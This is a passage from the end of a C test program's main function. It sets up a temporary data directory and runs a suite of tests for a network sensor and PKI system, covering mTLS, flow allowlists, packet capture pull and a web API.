    char tmpdir[] = "/tmp/ashwire_faz3_XXXXXX";
    assert(mkdtemp(tmpdir) != NULL);
    setenv("ASHWIRE_DATA_DIR", tmpdir, 1);
    ash_set_config_dir(tmpdir);

    printf("Running Faz 3 Zero-Spoof Sensor Network & Enterprise PKI Test Suite...\n");
    assert(storage_init() == 0);
    ids_init();
    behavior_init();

#ifdef HAVE_OPENSSL
    test_local_ca_mtls_and_exec(tmpdir);
#endif
    test_flow_allowlist_and_ipv6();
    test_flight_rec_and_remote_pcap_pull(tmpdir);
    test_faz3_web_api();

    flow_collector_cleanup();
    agent_server_cleanup();
    sensor_ca_cleanup();
    behavior_cleanup();
    ids_cleanup();
    storage_cleanup();

    printf("ALL FAZ 3 TESTS PASSED!\n");
    return 0;
}
